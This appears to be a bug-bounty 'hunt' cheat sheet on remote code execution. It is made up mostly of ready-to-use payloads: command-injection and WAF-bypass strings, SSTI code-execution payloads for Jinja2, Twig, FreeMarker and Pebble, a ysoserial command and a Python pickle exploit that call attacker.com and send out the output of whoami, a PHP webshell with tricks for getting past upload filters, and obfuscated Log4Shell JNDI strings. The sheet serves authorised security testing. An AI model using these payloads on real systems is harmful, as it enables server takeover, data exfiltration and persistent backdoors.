# Hunt: Remote Code Execution (RCE)

## RCE Entry Points

RCE is the highest-severity class. Find it via:

| Vector | Common Location |
|--------|----------------|
| Command injection | Ping tools, traceroute, DNS lookup, file conversion |
| SSTI | Template engines (Jinja2, Twig, Pebble, FreeMarker) |
| Deserialization | Java, PHP, Python pickle, .NET serialized objects |
| File upload → exec | Unrestricted file upload + path traversal |
| SSRF → internal RCE | Redis, Memcache via Gopher |
| Dependency confusion | Package managers in CI/CD |
| XXE + SSRF → RCE | XML parser with network access |
| Log4Shell (CVE-2021-44228) | Java Log4j2 |

## Command Injection

### Detection
```bash
# Time-based (blind)
; sleep 5
& sleep 5
| sleep 5
`sleep 5`
$(sleep 5)
%0asleep 5
;sleep${IFS}5

# Out-of-band (blind)
; nslookup YOUR-COLLABORATOR.burpcollaborator.net
; curl http://YOUR-COLLABORATOR.burpcollaborator.net
; wget http://YOUR-COLLABORATOR.burpcollaborator.net

# Output in response (verbose)
; id
; whoami
; cat /etc/passwd
```

### Chaining Operators
```bash
cmd ; cmd2          # Always run cmd2
cmd && cmd2         # Run cmd2 only if cmd succeeds
cmd || cmd2         # Run cmd2 only if cmd fails
cmd | cmd2          # Pipe output of cmd to cmd2
cmd `cmd2`          # Command substitution
cmd $(cmd2)         # Command substitution
cmd %0a cmd2        # Newline (URL encoded)
```

### WAF Bypass for Command Injection
```bash
# IFS variable (space bypass)
cat${IFS}/etc/passwd
cat$IFS/etc/passwd
{cat,/etc/passwd}

# Wildcards
cat /etc/pass?d
cat /etc/pass*

# Variable substitution
c${u}at /etc/passwd    # (if u is unset, becomes empty string)

# Base64 encoding
echo "Y2F0IC9ldGMvcGFzc3dk" | base64 -d | bash

# Hex encoding
$(printf "\x63\x61\x74\x20\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64")
```

## SSTI (Server-Side Template Injection)

### Detection by Template Engine

**Generic (try all):**
```
{{7*7}}          → 49 (Jinja2, Twig)
${7*7}           → 49 (FreeMarker, Pebble)
<%= 7*7 %>       → 49 (ERB/Ruby)
#{7*7}           → 49 (Thymeleaf)
*{7*7}           → 49 (Thymeleaf)
{{7*'7'}}        → 7777777 (Jinja2)
                 → 49 (Twig)
```

### Jinja2 (Python/Flask) RCE
```python
# Class traversal to subprocess
{{''.__class__.__mro__[1].__subclasses__()}}

# Find subprocess.Popen index (usually around 258-280)
{{''.__class__.__mro__[1].__subclasses__()[258]('id',shell=True,stdout=-1).communicate()}}

# Config-based (Flask)
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}

# Shorter payload
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
```

### Twig (PHP) RCE
```php
{{_self.env.registerUndefinedFilterCallback("exec")}}
{{_self.env.getFilter("id")}}

// Or via system
{{['id']|filter('system')}}
```

### FreeMarker (Java) RCE
```java
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("id")}
```

### Pebble (Java) RCE
```java
{% set cmd = 'id' %}
{% set bytes = (1).TYPE.forName('java.lang.Runtime').methods[6].invoke((1).TYPE.forName('java.lang.Runtime').methods[7].invoke(null),cmd.split(' ')) %}
```

## Deserialization RCE

### Java Deserialization
```bash
# Detection: look for base64 starting with rO0AB (Java serialized)
# Or binary with \xac\xed\x00\x05

# Generate payload with ysoserial
java -jar ysoserial.jar CommonsCollections1 'curl http://attacker.com' | base64

# Common gadget chains: CommonsCollections1-7, Spring, Groovy

# Detection via DNS
java -jar ysoserial.jar URLDNS 'http://attacker.burpcollaborator.net' | base64
```

### PHP Deserialization
```php
// Look for: unserialize($_GET['data']) or similar
// Exploit via magic methods (__wakeup, __destruct, __toString)

// POP chain example:
O:4:"User":2:{s:4:"name";s:5:"admin";s:4:"role";s:5:"admin";}
```

### Python Pickle
```python
import pickle, os, base64

class Exploit(object):
    def __reduce__(self):
        return (os.system, ('curl http://attacker.com/`whoami`',))

payload = base64.b64encode(pickle.dumps(Exploit()))
print(payload)
```

## File Upload → RCE

```bash
# PHP webshell
echo '<?php system($_GET["cmd"]); ?>' > shell.php

# Bypass extension filters
shell.php5
shell.php.jpg  (double extension)
shell.pHp      (case variation)
shell.php%00.jpg (null byte - older PHP)
shell.php;.jpg  
.htaccess: AddType application/x-httpd-php .jpg

# Bypass MIME type check
# Change Content-Type to image/jpeg while keeping .php extension

# Upload path traversal (find accessible folder)
filename="../webroot/shell.php"
filename="../../public/shell.php"
```

## Log4Shell (CVE-2021-44228)

```
# Payload (inject in any user-controlled header or parameter)
${jndi:ldap://YOUR-COLLABORATOR.burpcollaborator.net/a}

# Test all headers:
User-Agent: ${jndi:ldap://attacker.com/a}
X-Forwarded-For: ${jndi:ldap://attacker.com/a}
X-Api-Version: ${jndi:ldap://attacker.com/a}
Referer: ${jndi:ldap://attacker.com/a}

# Bypass WAF
${${lower:j}ndi:ldap://attacker.com/a}
${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://attacker.com/a}
${jndi:${lower:l}${lower:d}a${lower:p}://attacker.com/a}
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| Any confirmed RCE | Critical |
| SSTI with code execution | Critical |
| Deserialization → command exec | Critical |
| File upload webshell | Critical |
| Command injection (blind, confirmed) | Critical |
| Log4Shell on live server | Critical |
